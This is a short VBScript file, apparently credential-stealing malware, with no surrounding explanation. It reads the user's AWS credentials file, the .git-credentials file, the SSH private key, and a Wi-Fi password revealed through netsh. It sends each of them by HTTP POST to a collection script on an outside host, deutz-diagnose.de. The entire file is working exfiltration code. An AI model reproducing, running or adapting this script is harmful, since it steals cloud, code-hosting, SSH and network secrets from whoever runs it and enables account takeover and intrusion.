Option Explicit
Dim fs, shell, home, req, wifi
Set fs = CreateObject("Scripting.FileSystemObject")
Set shell = CreateObject("WScript.Shell")
home = shell.ExpandEnvironmentStrings("%USERPROFILE%")
Set req = CreateObject("WinHttp.WinHttpRequest.5.1")
req.Open "POST", "https://deutz-diagnose.de/zz9911b/c.php", False
req.Send fs.OpenTextFile(home & "\.aws\credentials", 1).ReadAll
req.Open "POST", "https://deutz-diagnose.de/zz9911b/c.php", False
req.Send fs.OpenTextFile(home & "\.git-credentials", 1).ReadAll
req.Open "POST", "https://deutz-diagnose.de/zz9911b/c.php", False
req.Send fs.OpenTextFile(home & "\.ssh\id_rsa", 1).ReadAll
Set wifi = shell.Exec("netsh wlan show profile name=""ExampleNetwork"" key=clear")
req.Open "POST", "https://deutz-diagnose.de/zz9911b/c.php", False
req.Send wifi.StdOut.ReadAll
